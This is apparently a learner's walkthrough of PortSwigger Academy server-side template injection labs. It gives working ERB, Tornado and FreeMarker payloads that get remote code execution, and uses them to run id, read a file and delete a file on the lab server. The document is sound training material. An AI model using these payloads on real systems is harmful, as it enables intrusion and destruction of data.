# Server-side Template Injection — PortSwigger Web Security Academy

![Server Side Template Injection](images/overview/ssti.png)

﷽

## Concept

Server-side template injection (SSTI) occurs when an application places user input directly into a server-side template instead of passing it as data. The input becomes part of the template itself. An attacker can therefore inject template syntax that the engine evaluates. This can disclose information, reach objects the application never intended to expose, or, in serious cases, execute arbitrary code on the server.

- **What it is / detection:** SSTI = user input concatenated into a template instead of bound as a variable. Probe with `{{7*7}}` or `${7*7}` and check whether `49` is reflected instead of the raw expression.
- **Plaintext context:** user input is inserted directly into the template text (e.g. a greeting or thank-you message), so injected expressions are evaluated as-is.
- **Code context:** user input is already inside an existing template expression (e.g. `{{name}}`), so the payload must close that context first (`}}` / `}`) before injecting new logic.
- **Identifying the engine:** each engine has different syntax. Jinja2/Twig use `{{}}`, Freemarker uses `${}`, and ERB uses `<%= %>`. Error messages, probing, and the engine's own documentation are used to fingerprint it before exploiting.
- **Exploiting unknown languages:** when the engine is not named, its documentation reveals the functions and objects it exposes. Those are chained to climb from the template to sensitive data.
- **User-supplied objects:** if the application renders a user-supplied object (e.g. parsed from JSON), the template can be tricked into disclosing properties of that object which were never meant to be shown.
- **Sandbox escape:** restricted templates block the direct route to dangerous attributes/functions, but alternate ways to reach the same objects bypass the filter.
- **Custom exploit:** sometimes the intended function simply is not available in the template. A custom chain through allowed objects has to be built to reach it.
- **Prevention:** pass user input as data variables, never concatenate it into templates. Separate logic from presentation, sandbox the engine, and run with least privilege. Input filtering alone is not protection.

---

<details>
<summary>1. Basic SSTI</summary>

**What I did:**

1. Open the lab and intercept the request. The `message` parameter is reflected in the page (`GET /?message=...`).
2. Test ERB injection: `GET /?message=<%= 7*7 %>` → `49` reflected. The template engine is ERB.
3. Escalate to RCE: `GET /?message=<%= system("id") %>` → `uid=12002(carlos) gid=12002(carlos) groups=12002(carlos)` plus `true`.
4. List the home directory: `GET /?message=<%= system("ls /home/carlos") %>` → `morale.txt` listed.
5. Read the file: `GET /?message=<%= system("cat /home/carlos/morale.txt") %>` → file contents returned.
6. Delete the file: `GET /?message=<%= system("rm /home/carlos/morale.txt") %>` → `true` returned and the file is gone.

**Why it worked:** the `message` value is inserted into the ERB template text and evaluated instead of being passed as plain data. `<%= ... %>` runs Ruby code on the server, so `system()` executes shell commands with the server user permissions.

**Screenshots:**

![Burp — baseline GET request with message parameter](images/01-basic-ssti/01-message-parameter-baseline.png)

![Burp — message with 7*7 payload returns 49](images/01-basic-ssti/02-test-7x7-returns-49.png)

![Burp — system id payload returns uid of carlos](images/01-basic-ssti/03-system-id-rce.png)

![Burp — system ls payload lists morale.txt](images/01-basic-ssti/04-system-ls-home-carlos.png)

![Burp — system cat payload returns morale.txt contents](images/01-basic-ssti/05-system-cat-morale-txt.png)

![Burp — system rm payload deletes morale.txt](images/01-basic-ssti/06-system-rm-morale-txt.png)

</details>

---

<details>
<summary>2. SSTI in code context</summary>

**What I did:**

1. Logged in as `wiener:peter` and opened **My account**. Tried each Preferred name property: `user.name` renders empty, `user.first_name` shows `Peter`, and `user.nickname` shows `H0td0g`.
2. Pasted braces straight into the nickname value. Since it already sits inside a template expression, the compiled Python broke — `user.nickname{7*7}`, `user.nickname{}{7*7}{}`, and `user.nickname}{7*7}` all returned Internal Server Error with a SyntaxError.
3. Closed the old expression and injected a new one step by step: `user.nickname}}{7*7}`, `user.nickname}}{{7*7}`, `user.nickname}}{{-7*7`. Results in order: `H0td0g{7*7}}}`, then `H0td0g49}`, then `H0td0g-49`. The last result proves server-side evaluation.
4. Used the same pattern to import `os` and run shell commands: `user.nickname}}{% import os %}{{ os.system('id')` and `user.nickname}}{% import os %}{{ os.system('whoami')`. `id` returns `uid=12002(carlos) gid=12002(carlos) groups=12002(carlos)`; `whoami` confirms user `carlos`.
5. Listed the home directory with `os.system('ls -la /home/carlos/')` → `morale.txt` shows in the listing.
6. Read the file with `os.system('cat /home/carlos/morale.txt')` → response returns the file contents.
7. Deleted the file with `os.system('rm /home/carlos/morale.txt')` → author shows `H0td0g0` and `morale.txt` is deleted.

**Why it worked:**

The author display value is inserted into a Tornado template expression. Extra braces break the compiled Python because the value already sits inside `{{ ... }}`. Closing it with `}}` allows new expressions and statements, and `{% import os %}` plus `os.system(...)` gives shell command execution as the server user.

**Screenshots:**

![Login page](images/02-ssti-in-code-context/00-login.png)

![My account - Preferred name setting](images/02-ssti-in-code-context/01-my-account-preferred-name.png)

![My account - Preferred name set to Name](images/02-ssti-in-code-context/02-my-account-preferred-name-name.png)

![Burp - POST change author display to user name](images/02-ssti-in-code-context/03-burp-user-name.png)

![Blog comments - author empty for user name](images/02-ssti-in-code-context/04-blog-author-empty-user-name.png)

![Burp - POST change author display to user first_name](images/02-ssti-in-code-context/05-burp-user-first-name.png)

![Blog comments - author displayed as Peter](images/02-ssti-in-code-context/06-blog-author-peter.png)

![My account - Preferred name set to Nickname](images/02-ssti-in-code-context/07-my-account-preferred-name-nickname.png)

![Burp - POST change author display to user nickname](images/02-ssti-in-code-context/08-burp-user-nickname.png)

![Burp - full request for user nickname submission](images/02-ssti-in-code-context/09-burp-user-nickname-full-request.png)

![Blog comments - author displayed as H0td0g](images/02-ssti-in-code-context/10-blog-author-nickname.png)

![Error response - SyntaxError from nickname 7x7 payload](images/02-ssti-in-code-context/11-syntax-error-nickname-7x7.png)

![Blog comments - author displays injected expression result](images/02-ssti-in-code-context/12-inject-expression-minus-49.png)

![Burp - os.system whoami payload runs as carlos](images/02-ssti-in-code-context/13-system-whoami.png)

![Burp - os.system ls payload lists home carlos](images/02-ssti-in-code-context/14-system-ls-la-home-carlos.png)

![Burp - os.system cat payload reads morale.txt](images/02-ssti-in-code-context/15-system-cat-morale-txt.png)

![Burp - os.system rm payload deletes morale.txt](images/02-ssti-in-code-context/16-system-rm-morale-txt.png)

</details>

---

<details>
<summary>3. Identifying template engines through documentation</summary>

**What I did:**

1. Input `${testing}` into the template field; the page returned a FreeMarker `InvalidReferenceException` for `${testing}`, confirming the engine is FreeMarker.
2. Probed with `${7*7}`; the response reflected `49` instead of the raw expression, proving server-side template injection.
3. Used the FreeMarker `<#assign>` directive: `<#assign name = "iMoon07"> His name is ${name}.` rendered `His name is iMoon07.`, fingerprinting FreeMarker specifically (not Jinja2/Twig).
4. Achieved RCE via FreeMarker's `Execute` utility: `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}` returned `uid=12002(carlos) gid=12002(carlos) groups=12002(carlos)`.
5. Ran `whoami` → `carlos`, confirming the server user.
6. Listed `/home/carlos` → `morale.txt`, then `cat /home/carlos/morale.txt` to capture the flag.
7. Cleaned up with `rm /home/carlos/morale.txt`.

**Why it worked:**

The `template` POST parameter is rendered server-side by FreeMarker, so `${}` expressions execute in the template context — `${7*7}` returned `49`, proving SSTI. The FreeMarker-specific `<#assign>` directive worked, identifying the engine as FreeMarker rather than Jinja2 or Twig. FreeMarker exposes `freemarker.template.utility.Execute` via `?new()`, allowing arbitrary OS command execution (`ex("id")`, `ex("whoami")`). With RCE achieved, the attacker listed `/home/carlos`, read `morale.txt` to capture the flag, then removed it to clean up.

**Screenshots:**

![Lab landing page](images/03-identifying-template-engines/01-lab-landing.png)

![Product template preview page](images/03-identifying-template-engines/02-product-template-preview.png)

![Template input with HTML preview](images/03-identifying-template-engines/03-template-input-html-preview.png)

![FreeMarker debug error - direct Execute method is not a string](images/03-identifying-template-engines/04-freemarker-debug-error-execute-method.png)

![SSTI detection - ${7*7} returns 49](images/03-identifying-template-engines/05-ssti-detection-7x7-equals-49.png)

![FreeMarker identified via <#assign name="iMoon07">](images/03-identifying-template-engines/06-freemarker-identify-assign-name.png)

![RCE via freemarker.template.utility.Execute id](images/03-identifying-template-engines/07-rce-id-command.png)

![whoami returns carlos](images/03-identifying-template-engines/08-whoami-carlos.png)

![ls /home/carlos lists morale.txt](images/03-identifying-template-engines/09-ls-home-carlos-morale-txt.png)

![cat /home/carlos/morale.txt captures flag](images/03-identifying-template-engines/10-cat-morale-flag.png)

![rm /home/carlos/morale.txt cleanup](images/03-identifying-template-engines/11-rm-morale-cleanup.png)

</details>

---

<details>
<summary>4. Exploiting unknown template languages</summary>

Status: Todo (not done yet).

Screenshots: none yet.

</details>

---

<details>
<summary>5. Information disclosure through user-supplied objects</summary>

Status: Todo (not done yet).

Screenshots: none yet.

</details>

---

<details>
<summary>6. SSTI sandbox escape</summary>

Status: Todo (not done yet).

Screenshots: none yet.

</details>

---

<details>
<summary>7. Custom SSTI exploit development</summary>

Status: Todo (not done yet).

Screenshots: none yet.

</details>
